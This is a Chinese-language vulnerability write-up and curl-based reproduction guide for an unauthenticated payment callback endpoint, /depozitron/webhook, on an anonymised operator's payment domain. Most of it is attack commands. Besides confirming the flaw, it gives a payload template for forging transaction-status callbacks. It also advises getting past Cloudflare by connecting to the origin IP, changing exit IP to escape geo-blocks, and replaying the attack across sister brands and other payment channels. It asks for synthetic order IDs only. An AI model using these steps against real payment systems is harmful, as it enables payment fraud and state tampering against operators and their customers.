# Depozitron 支付回调 /depozitron/webhook 零鉴权（匿名 POST 直入交易处理）

## 缺陷本质
Spring MVC 注册的 `POST /depozitron/webhook` 是 Depozitron 支付通道的回调落地端，缺三层校验：
1. **无签名校验**：不校验回调体 HMAC/RSA 签名（实际业务里 Depozitron 会带签名，接收端没验）。
2. **无来源校验**：不做来源 IP/域名白名单。
3. **无认证头校验**：网关配置里出现过 `AuthHeader: token` 一类字段，但接收端忽略该头——带与不带响应逐字节相同。

结果：任意匿名请求直接进入交易查询/通知处理业务层。返回的业务错误
`{"message":"Transakcija nije pronadjena",...}` 说明请求已被当作合法回调去查交易，
只是随机 body 查不到单；一旦提供真实交易标识即可驱动状态机（伪造支付成功 → 订单置已付；
伪造失败/退款 → 覆盖原状态）。

## 前置条件
- 无需任何账号、凭据、Cookie、签名。
- 端点公网可达（Cloudflare 前置时也可 --resolve 源站 IP 直连；本机挂系统代理必须 `--noproxy '*'`，否则拿到代理污染码）。
- 反序列化对象里 `id` 类字段必须能解析成 `Long`，否则 Jackson 400。

## 复现步骤
```bash
H=payment.<operator-domain>
C=(curl -sk --noproxy '*')

# 0) 负对照：不存在的 path 必须 404（排除 catch-all）
"${C[@]}" -X POST -H 'Content-Type: application/json' -d '{}' \
  https://$H/zzq9f3a2c-rand -w '\n%{http_code} %{size_download}\n'
#   期望 404 252B {"status":404,"exception":"...NoResourceFoundException",...}

# 1) 方法基线：GET → 405，Allow: POST
"${C[@]}" -i https://$H/depozitron/webhook | head -12
#   期望 405 236B application/json，exception=HttpRequestMethodNotSupportedException，Allow: POST

# 2) 主判据：匿名 POST 空 JSON
"${C[@]}" -X POST -H 'Content-Type: application/json' -d '{}' \
  https://$H/depozitron/webhook -w '\n%{http_code} %{size_download}\n'
#   成立：200 122B {"message":"Transakcija nije pronadjena","locations":null,"code":null,
#                    "url":null,"amountWithTax":null,"access_token":null}

# 3) 姊妹实例：换 payment.<另一分支域> 重放，响应逐字节相同
#   （同一支付集群不同 vhost 常共用一个镜像，全族未验签）

# 4) 排误判：加疑似鉴权头，md5 应不变
"${C[@]}" -X POST -H 'Content-Type: application/json' -H 'AuthHeader: token' -d '{}' \
  https://$H/depozitron/webhook | md5sum
#   与第 2 步同 md5（本例 d00aaf12933bd49310b7c6703114923a）→ 该头不构成门

# 5) 影响验证（只用合成/自建订单号，确认状态联动即可，勿动真实资金）
"${C[@]}" -X POST -H 'Content-Type: application/json' \
  -d '{"id":<Long 交易号>,"status":"<目标状态>"}' https://$H/depozitron/webhook
```

## 判据表（四发闭环）
| 步骤 | 期望 | 说明 |
|---|---|---|
| 随机 path POST | 404 + NoResourceFoundException | 排除 catch-all / 反向代理兜底 |
| GET /depozitron/webhook | 405 + Allow: POST | 证明是真实 Spring handler 且只挂 POST |
| 匿名 POST {} | 200 + 业务错误 JSON | 无签名/无认证即进业务层 |
| 带 AuthHeader: token | 与上一步 md5 相同 | 该配置项未被实施 |

## 失败常见原因
- **404 + NoResourceFoundException**：路径前缀/大小写不对，或该实例没装 Depozitron；换 `payment.*` 其它 vhost 或找 `/webhook`、`/callback`、`/notify` 同族路径。
- **400 + Jackson 报错**：body 不是合法 JSON 或 `id` 传成了字符串——端点存在，只是载荷类型不对。
- **405 且 Allow 不含 POST**：回调走别的路径/方法。
- **Cloudflare 403 / 国家封锁页**：换出口 IP，或 `--resolve` 源站 IP + 保持 Host 直连。
- **200 但是 SPA 首页**：命中了前端反向代理 catch-all，检查 content-type 与正文是否为业务 JSON。

## 影响面与边界
可匿名伪造充值/提现回调，驱动交易状态机（订单置已付、状态覆盖、余额联动）。
实际打之前先确认目标是否自己对账（多数支付网关会在对账时用上游账单校正），
不要用真实交易标识试，合成无效载荷足以定性。

## 同族横向排查
1. 同一支付集群的其他 vhost（payment.&lt;brand1&gt; / payment.&lt;brand2&gt;）逐个重放，常一起未验签。
2. 同网关其它通道回调（IPS、PaySera、Stripe 风格路径）分别做「GET 405 / 匿名 POST 空体」两发判定。
3. 若某通道返回 401/403 或有 `sign` 必填报错 → 该通道有校验，别硬打。